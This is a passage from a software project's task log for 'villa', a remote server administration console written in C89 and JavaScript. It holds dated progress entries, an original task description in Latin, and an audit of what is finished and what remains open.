  only when broken; probe / act / action / abort with key + alias from
  JS; transmittere unchanged). C-side auto-probe removed (only the
  first probe at start-up remains); JS will own the schedule and the
  index. JS will note the time of the last probe — the snapshot does
  not carry a clock (on purpose: the agent stays without a time
  source). Suite 108/108, villa_agens FULL, smoke FULL. REMAINING:
  V4b-3 the whole face (index.html — double rendering, the index from
  servus entities, detail, actions, comments, diff-poll), then V4b-4
  smoke + live bar.
- 2026-07-30: V4B-3 DONE (057d889): the whole console face — the index
  from servus entities (+ the fallback slot as its own row), the
  three-way dot, probe age stamped by JS, a 30 s JS-side schedule,
  detail (vitals / services with restart + logs / sites / hidden units
  / a command box with stop / output), entity comments (a slot without
  an entity excluded — an event is never written to a thing that does
  not exist), static forms never re-rendered (focus-safe), serialised
  diff-poll. JS syntax checked through JavaScriptCore; smoke FULL. THE
  REAL GATE = Fran's eyes: ./apps/villa/villa.sh (regenerates the
  capsule itself). CUT FROM SCOPE (on purpose): units observed per
  server from 'servitium' [service] entities are NOT linked — the
  service seed in Fran's world has a 2-field schema (no 'servus'
  field; the relation was in the spec but the V4a seed omitted it) and
  _genus_adest does not update existing seeds, so the link needs a
  seed evolution (the forum's kind editor or a definition change).
  Fallback = nginx.service. Follows with V4b-4 (smoke choreography +
  live bar).
- 2026-07-30: V4B-4 MACHINE DONE (4851095): the face's smoke
  (-fumus-facies, a real window, IS choreography with a verdict and a
  message, a budget of 300 ticks; the stub tells probe from action in
  the script) — FULL on the first run; the services link LIVE (the
  kind evolved by definition change 01KYT8VHAY in the live world + the
  C seed brought into line; the face passes units per server, an empty
  list is never sent; the form 'servitium observare'). Suite 108/108,
  smoke both legs. NOTE ON THE EXTERNAL ARC: the first red case
  (connection timeout = Fran's local network; the box proved UP from
  the claude.ai/smaragda vantage) shows the external probe needs an
  EXTERNAL vantage — a probe from the same machine would say
  'everything is down'; only a foreign vantage proves 'the box is
  alive, the route is dead'. ONLY THE LIVE BAR REMAINS (Fran's hand):
  add the smaragda entity, observe services (smaragda / nginx /
  litestream), logs, a harmless restart, the note origo:villa found in
  the forum world, a comment re-read through MCP. After the bar: villa
  V1 COMPLETE; to follow as their own tasks — the external probe (tls
  incremental or a helper process), the kind-collision guard (review
  IV), V5 / V6 from the old order already absorbed into V4b.

## Original (Latin)
titulus: app vitrea: administratio et provisio servi remoti

corpus: App vitrea prima vera: servum remotum administrare (et fortasse provisionare). QUOD HODIE POSSUMUS: APIs provisorum (Hetzner/DO etc.) = HTTPS+JSON purum — http_exsequi + tls + json iam exstant. DRACO: SSH in C89 = cryptographia magna; VITARE per (a) bootstrap semel per ssh(1) systematis, (b) agentem domesticum in servo (daemon hospitium-basatus, TLS + tessera). NOTA: agens remotus in Linux curreret — prima pressura verae portationis (stratum platformae probaretur). Consumptor trahens pro componentibus web + thematibus + s3.

## Audit (2026-12-15)
verdict: partly done
evidence: villa V1 is in the tree: apps/villa/{villa.c, villa.sh,
  fumus.sh, assets/}, include/processus.h + lib/processus_posix.c,
  lib/cliens_tabularii.c, include/villa_lectores.h,
  include/villa_agens.h + lib/villa_agens.c, tls_certificatum_obtinere
  (include/tls.h 269). Review fixes I-III are in: _terminum_reliquum
  with the p->messus guard (lib/processus_posix.c 156-161) and the
  255-character unit-name limit (lib/villa_agens.c 200-205); the
  timeout clock is now monotonic (processus_posix.c 123-128). Still
  open: review IV — _genus_adest (lib/villa_agens.c 783-806) still
  matches on the key alone; the minor point that cliens_tabularii
  still spawns with system() (lib/cliens_tabularii.c 60); the external
  probe; provisioning (deferred by the interview). Whether Fran's live
  bar was done I cannot tell from the code.
suggest: rewrite — close villa V1 after the live bar, and split the
  remainder into its own items (kind-collision guard, external probe
  from an outside vantage, provisioning)
